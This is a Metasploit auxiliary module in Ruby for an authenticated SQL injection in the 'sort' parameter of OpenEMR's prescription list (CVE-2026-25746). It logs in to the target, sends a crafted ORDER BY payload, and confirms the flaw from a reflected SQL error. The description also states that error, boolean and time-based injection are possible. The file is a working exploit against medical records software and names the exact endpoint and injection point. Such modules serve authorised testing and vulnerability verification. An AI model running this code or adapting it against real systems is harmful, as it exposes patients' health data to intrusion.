##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Authenticated SQL Injection in Prescription List sort',
        'Description' => %q{
          Authenticated SQL injection (CWE-89) in OpenEMR prior to 8.0.0.
          C_Prescription::list_action (Prescription::prescriptions_factory) concatenates
          the GET 'sort' parameter into an ORDER BY clause without sanitization, reachable
          at /controller.php?prescription=&list=&id=<pid>&sort=<inj>. An authenticated user
          with the patients/rx ACL can inject SQL (error/boolean/time based). This module
          confirms the vulnerability via a reflected SQL error (read-only).
        },
        'Author' => [
          'ChrisSub08',           # Original PoC author
          'Rezwanul Haque',       # CVE researcher
          'AMENDER'               # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25746']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'Username for authentication', 'admin']),
        OptString.new('PASSWORD', [true, 'Password for authentication', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptInt.new('PATIENT_ID', [true, 'Patient ID to use in the request', 1])
      ]
    )
  end

  def target_uri
    normalize_uri(datastore['TARGETURI'])
  end

  def openemr_login
    site = datastore['SITE']
    username = datastore['USERNAME']
    password = datastore['PASSWORD']

    # Phase 1: Seed the PHP session by hitting login screen
    print_status('Seeding PHP session via login screen...')
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri, 'interface', 'login', 'login.php'),
      'vars_get' => { 'site' => site }
    )

    unless res
      print_error('Failed to connect to login page')
      return nil
    end

    cookies = res.get_cookies
    vprint_status("Session cookies after login page: #{cookies}")

    # Phase 2: POST login credentials
    print_status("Authenticating as '#{username}'...")
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => username,
        'clearPass' => password,
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response from login POST')
      return nil
    end

    # Update cookies if new ones provided
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    location = res.headers['Location'].to_s

    # Check for login failure indicators
    if location.include?('login_screen.php') || location.include?('error=1')
      print_error('Login failed - invalid credentials or site')
      return nil
    end

    if res.body.to_s.include?('login_screen.php') || res.body.to_s.downcase.include?('authentication')
      print_error('Login failed - authentication error in response body')
      return nil
    end

    # Phase 3: Two-phase login finalization - must follow token_main redirect
    unless location.include?('token_main')
      print_error("Login did not return token_main redirect. Location: #{location}")
      return nil
    end

    print_status('Finalizing session via token_main redirect...')

    # Build the redirect URI
    if location.start_with?('/')
      redirect_uri = location
    elsif location.start_with?('http')
      # Extract path from full URL
      redirect_uri = URI.parse(location).request_uri
    else
      redirect_uri = normalize_uri(target_uri, location)
    end

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => redirect_uri,
      'cookie' => cookies
    )

    unless res
      print_error('Failed to finalize session via token_main')
      return nil
    end

    # Update cookies after finalization
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    print_good('Authentication successful')
    cookies
  end

  def send_injection_request(cookies, sort_value)
    site = datastore['SITE']
    patient_id = datastore['PATIENT_ID']

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri, 'controller.php'),
      'cookie' => cookies,
      'vars_get' => {
        'prescription' => '',
        'list' => '',
        'id' => patient_id.to_s,
        'sort' => sort_value,
        'site' => site
      }
    )

    res
  end

  def run
    marker = 'amndr_no_such_tbl_x7'

    # Authenticate and get session cookies
    cookies = openemr_login
    unless cookies
      print_error('Authentication failed - cannot proceed')
      return
    end

    # Send benign request (valid ORDER BY value)
    print_status('Sending benign request with sort=1...')
    benign_res = send_injection_request(cookies, '1')

    unless benign_res
      print_error('Failed to get response for benign request')
      return
    end

    benign_body = benign_res.body.to_s

    # Check for session issues
    if benign_body.include?('Site ID is missing')
      print_error('Site ID missing from session - authentication issue')
      return
    end

    benign_has_error = benign_body.downcase.include?('sql statement failed') ||
                       benign_body.downcase.include?('query failed')

    # Send injection request with non-existent table reference
    injection_payload = "(SELECT 1 FROM #{marker})"
    print_status("Sending injection request with sort=#{injection_payload}...")
    inject_res = send_injection_request(cookies, injection_payload)

    unless inject_res
      print_error('Failed to get response for injection request')
      return
    end

    inject_body = inject_res.body.to_s

    # Check for session issues
    if inject_body.include?('Site ID is missing')
      print_error('Site ID missing from session - authentication issue')
      return
    end

    # Verify SQL injection: injection should cause error with marker, benign should not
    inject_has_error = (inject_body.downcase.include?('sql statement failed') ||
                        inject_body.downcase.include?('query failed')) &&
                       inject_body.include?(marker)

    if inject_has_error && !benign_has_error
      print_good('CVE-2026-25746 CONFIRMED - ORDER BY SQL injection in prescription sort parameter')

      # Extract and display the SQL error snippet
      error_idx = inject_body.downcase.index('sql statement failed')
      error_idx ||= inject_body.downcase.index('query failed')

      if error_idx
        snippet = inject_body[error_idx, 300]
        print_good("SQL Error snippet: #{snippet}")
      end

      # Report the vulnerability
      report_vuln(
        host: rhost,
        port: rport,
        name: name,
        refs: references,
        info: "SQL injection confirmed in prescription sort parameter. Marker '#{marker}' reflected in SQL error."
      )
    else
      print_error('Vulnerability not confirmed')
      vprint_status("Benign has error: #{benign_has_error}")
      vprint_status("Injection has error with marker: #{inject_has_error}")
      vprint_status("Response preview: #{inject_body[0, 200]}")
    end
  end
end